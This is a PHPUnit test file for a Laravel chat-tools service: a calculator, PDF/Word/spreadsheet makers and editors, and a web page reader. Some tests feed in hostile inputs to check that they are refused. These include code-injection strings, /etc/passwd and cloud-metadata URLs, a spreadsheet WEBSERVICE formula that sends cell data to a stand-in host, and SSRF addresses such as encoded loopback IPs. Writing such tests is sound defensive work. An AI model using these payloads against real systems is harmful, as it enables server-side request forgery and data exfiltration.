<?php

declare(strict_types=1);

namespace Tests\Unit;

use App\Services\AttachmentExtractor;
use App\Services\ChatTools\Calculator;
use App\Services\ChatTools\DocumentMaker;
use App\Services\ChatTools\Sheets;
use App\Services\ChatTools\Toolbox;
use App\Services\ChatTools\ToolException;
use App\Services\ChatTools\WebPage;
use App\Services\ChatTools\WordEditor;
use Illuminate\Http\Client\Request;
use Illuminate\Support\Facades\Http;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Test;
use Tests\TestCase;

class ChatToolsTest extends TestCase
{
    /** @var list<string> */
    private array $temporary = [];

    protected function tearDown(): void
    {
        array_map('unlink', $this->temporary);
        WebPage::$resolver = null;

        parent::tearDown();
    }

    private function file(string $bytes, string $type): string
    {
        $path = sys_get_temp_dir().'/'.uniqid('alat', true).'.'.$type;
        file_put_contents($path, $bytes);

        return $this->temporary[] = $path;
    }

    // ── Calculator ──────────────────────────────────────────────────────────

    /** @return list<array{string, string}> */
    public static function sums(): array
    {
        return [
            ['2 + 3 * 4', '14'],
            ['-2^2', '-4'],
            ['(1 + 2) * 3%', '0.09'],
            ['0.1 + 0.2', '0.3'],
            ['1500000 * 11%', '165000'],
            ['round(avg(80, 75.5, 90) * 40%, 2)', '32.73'],
            ['median(3, 1, 2, 10)', '2.5'],
            ['stdev(1, 2, 3, 4)', '1.2909944487'],
            ['days("2027-01-12", "2027-02-01")', '20'],
            ['12 × 3 ÷ 4', '9'],
            ['100', '100'],
        ];
    }

    #[Test]
    #[DataProvider('sums')]
    public function sums_are_exact(string $expression, string $result): void
    {
        $this->assertSame($result, Calculator::evaluate($expression));
    }

    /** @return list<array{string}> */
    public static function nonsense(): array
    {
        return [['1/0'], ['1.500.000 + 1'], ['system("ls")'], ['phpinfo()'], ['10 -'], ['2(3)'], [''], [str_repeat('(', 5000)], ['9^9^9'], ['sqrt(-1)'], ['$x']];
    }

    #[Test]
    #[DataProvider('nonsense')]
    public function anything_else_is_an_error_and_never_code(string $expression): void
    {
        $this->expectException(ToolException::class);

        Calculator::evaluate($expression);
    }

    // ── Documents ───────────────────────────────────────────────────────────

    #[Test]
    public function a_document_is_made_from_html_or_markdown(): void
    {
        $html = '<h1>Surat &amp; Undangan</h1><p>Yth. <b>Wali Murid</b></p><table><tr><th>No</th></tr><tr><td>Satu</td></tr></table>';
        $markdown = "# Surat\n\nYth. **Wali Murid**\n\n| No |\n|---|\n| Satu |";

        foreach ([$html, $markdown] as $content) {
            $word = (string) AttachmentExtractor::extract($this->file(DocumentMaker::word($content, fn () => null), 'docx'), Toolbox::DOCX);
            $pdf = (string) AttachmentExtractor::extract($this->file(DocumentMaker::pdf($content, fn () => null), 'pdf'), 'application/pdf');

            foreach ([$word, $pdf] as $text) {
                $this->assertStringContainsString('Surat', $text);
                $this->assertStringContainsString('Wali Murid', $text);
                $this->assertStringContainsString('Satu', $text);
                $this->assertStringNotContainsString('**', $text);
            }
        }
    }

    #[Test]
    public function a_document_never_fetches_an_address_or_a_file_of_the_server(): void
    {
        Http::preventStrayRequests();

        foreach (['http://169.254.169.254/x.png', '/etc/passwd', 'file:///etc/passwd'] as $source) {
            foreach (['pdf', 'word'] as $kind) {
                try {
                    DocumentMaker::$kind('<p>Isi</p><img src="'.$source.'">', fn () => null);
                    $this->fail('The picture should have been refused.');
                } catch (ToolException $e) {
                    $this->assertStringContainsString('tidak ada', $e->getMessage());
                }
            }
        }

        $pdf = DocumentMaker::pdf('<p style="background: url(http://jahat.test/a.png)">Isi</p><style>p{background:url(/etc/passwd)}</style><annotation file="/etc/passwd" content="x" />', fn () => null);

        $this->assertStringNotContainsString('EmbeddedFile', $pdf);
    }

    #[Test]
    public function a_workbook_keeps_numbers_formulas_and_leading_zeros_apart(): void
    {
        [$bytes, $notes] = Sheets::make([['name' => 'Nilai: 7A', 'rows' => [
            ['NIS', 'Nama', 'UTS', 'UAS', 'Rata-rata'],
            ['0012', 'Budi', '80', '90.5', '=AVERAGE(C2:D2)'],
            ['0013', '=WEBSERVICE("http://jahat.test/"&A1)', '85%', '1', '=C3/0'],
        ]]]);

        $text = Sheets::text($this->file($bytes, 'xlsx'), 10000);

        $this->assertStringContainsString('2 | 0012 | Budi | 80 | 90.5 | 85.25 (=AVERAGE(C2:D2))', $text);
        $this->assertStringContainsString('| 0.85 |', $text);
        $this->assertStringContainsString('#DIV/0!', $notes[0]);
        // Kept as words: worked out, it would send the sheet to a stranger.
        $this->assertStringNotContainsString('<f>WEBSERVICE', (string) file_get_contents('zip://'.end($this->temporary).'#xl/worksheets/sheet1.xml'));
    }

    #[Test]
    public function cells_and_rows_of_a_workbook_are_changed(): void
    {
        [$bytes] = Sheets::make([['name' => 'Nilai', 'rows' => [['Nama', 'Nilai'], ['Budi', '80'], ['Sari', '75'], ['Jumlah', '=SUM(B2:B3)']]]]);

        [$edited] = Sheets::edit($this->file($bytes, 'xlsx'), [
            'cells' => [['sheet' => 'Nilai', 'cell' => 'b2', 'value' => '100']],
            'append_rows' => [['values' => ['Tono', '60']]],
            'delete_rows' => [['row' => 3]],
        ], false);

        $text = Sheets::text($this->file($edited, 'xlsx'), 10000);

        $this->assertStringContainsString('2 | Budi | 100', $text);
        $this->assertStringContainsString('3 | Jumlah | 100', $text);
        $this->assertStringContainsString('4 | Tono | 60', $text);
        $this->assertStringNotContainsString('Sari', $text);
    }

    #[Test]
    public function a_csv_file_stays_csv(): void
    {
        [$edited] = Sheets::edit($this->file("Nama,Nilai\nBudi,80\n", 'csv'), ['cells' => [['cell' => 'B2', 'value' => '90']]], true);

        $this->assertSame("\"Nama\",\"Nilai\"\n\"Budi\",\"90\"", trim(str_replace("\r", '', $edited)));
    }

    #[Test]
    public function a_wrong_sheet_or_cell_is_named_in_the_error(): void
    {
        [$bytes] = Sheets::make([['name' => 'Nilai', 'rows' => [['a']]]]);

        foreach ([[['sheet' => 'Tidak ada', 'cell' => 'A1'], 'Nilai'], [['cell' => '1A'], 'B5']] as [$cell, $hint]) {
            try {
                Sheets::edit($this->file($bytes, 'xlsx'), ['cells' => [$cell]], false);
                $this->fail('Should have been refused.');
            } catch (ToolException $e) {
                $this->assertStringContainsString($hint, $e->getMessage());
            }
        }
    }

    #[Test]
    public function a_word_file_is_edited_in_place(): void
    {
        $path = $this->file(DocumentMaker::word(
            '<h1>SMP Harapan</h1><p>Tanggal rapat: 12 <b>Januari</b> 2027 di aula.</p><p>Penutup</p><p>Dihapus</p><table><tr><td>Budi</td><td>80</td></tr></table>',
            fn () => null,
        ), 'docx');

        $results = (new WordEditor)->edit($path, [
            // Over three pieces with different styles.
            ['action' => 'replace', 'find' => '12 Januari 2027', 'text' => '25 Februari 2028'],
            ['action' => 'insert_after', 'find' => 'Penutup', 'text' => "Hormat kami,\nKepala <Sekolah>"],
            ['action' => 'insert_row_after', 'find' => 'Budi', 'cells' => ['Sari', '95']],
            ['action' => 'delete_paragraph', 'find' => 'Dihapus'],
            ['action' => 'replace', 'find' => 'tidak ada', 'text' => 'x'],
        ]);

        $text = (string) AttachmentExtractor::extract($path, Toolbox::DOCX);

        $this->assertStringContainsString('Tanggal rapat: 25 Februari 2028 di aula.', $text);
        $this->assertStringContainsString("Hormat kami,\nKepala <Sekolah>", $text);
        $this->assertStringContainsString('Sari', $text);
        $this->assertStringNotContainsString('Dihapus', $text);
        $this->assertStringContainsString('TIDAK DITEMUKAN', $results[4]);
    }

    #[Test]
    public function an_edit_that_changes_nothing_is_an_error(): void
    {
        $this->expectException(ToolException::class);

        (new WordEditor)->edit($this->file(DocumentMaker::word('<p>Isi</p>', fn () => null), 'docx'), [['action' => 'replace', 'find' => 'lain', 'text' => 'x']]);
    }

    // ── Web pages ───────────────────────────────────────────────────────────

    #[Test]
    public function a_page_is_read_as_text_with_its_links(): void
    {
        WebPage::$resolver = fn () => ['93.184.216.34'];
        Http::fake([
            'situs.test/lama' => Http::response('', 301, ['Location' => '/baru']),
            'situs.test/baru' => Http::response('<title>Kabar</title><nav>menu</nav><h1>Judul</h1><script>x()</script><p>Isi <a href="lain#a">tautan</a></p>', 200, ['Content-Type' => 'text/html']),
        ]);

        $page = WebPage::read('https://situs.test/lama');

        $this->assertSame('Kabar', $page['title']);
        $this->assertSame('https://situs.test/baru', $page['url']);
        $this->assertSame("# Judul\n\nIsi [tautan](https://situs.test/lain)", $page['text']);
        $this->assertSame(['https://situs.test/lain'], $page['links']);
    }

    /** @return list<array{string}> */
    public static function privateAddresses(): array
    {
        return [
            ['http://127.0.0.1/'], ['http://localhost/'], ['http://[::1]/'], ['http://169.254.169.254/latest'], ['http://10.0.0.5/'],
            ['http://0x7f000001/'], ['http://2130706433/'], ['http://dalam.test/'], ['http://situs.test:3306/'], ['file:///etc/passwd'],
            ['http://user:pass@situs.test/'], ['http://situs.test/pindah'],
        ];
    }

    #[Test]
    #[DataProvider('privateAddresses')]
    public function nothing_inside_the_servers_network_is_opened(string $url): void
    {
        WebPage::$resolver = fn (string $host) => $host === 'dalam.test' ? ['192.168.1.10'] : ['93.184.216.34'];
        Http::fake(['situs.test/pindah' => Http::response('', 302, ['Location' => 'http://192.168.1.1/admin'])]);

        try {
            WebPage::read($url);
            $this->fail('Should have been refused.');
        } catch (ToolException) {
            Http::assertNotSent(fn (Request $request): bool => $request->url() !== 'http://situs.test/pindah');
        }
    }
}
